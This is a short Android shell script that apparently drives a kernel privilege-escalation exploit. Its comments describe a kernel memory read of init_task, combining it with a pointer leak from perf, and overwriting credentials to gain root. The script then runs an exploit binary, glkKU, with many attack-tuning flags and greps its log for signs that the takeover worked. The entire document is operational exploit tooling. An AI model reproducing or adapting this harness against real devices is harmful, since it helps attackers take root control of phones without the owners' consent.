#!/system/bin/sh
# L5 with the one-read task derivation: kread the low half of init_task.tasks.prev,
# borrow the high half from perf's leak, then cred -> verify (free) -> pid0.
#   $1 = tag
cd /data/local/tmp || exit 1
TAG=${1:-l1}
LOG=/data/local/tmp/lw_$TAG.log
echo "tag=$TAG boot_id=$(cat /proc/sys/kernel/random/boot_id)"
env GLK_L5=1 GLK_TASK_LOW32=1 GLK_SIGKICK=1 GLK_SHIFT=4 \
    GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
    GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
    GLK_ARM_CHILD=1 \
    timeout 500 ./glkKU --load-prebuilt-profile ./profile.bin > "$LOG" 2>&1
echo "rc=$?"
grep -E 'child_pid|L5 low32|L5:|child uid|VICTIM IS|did not report|success=' "$LOG" | tail -14
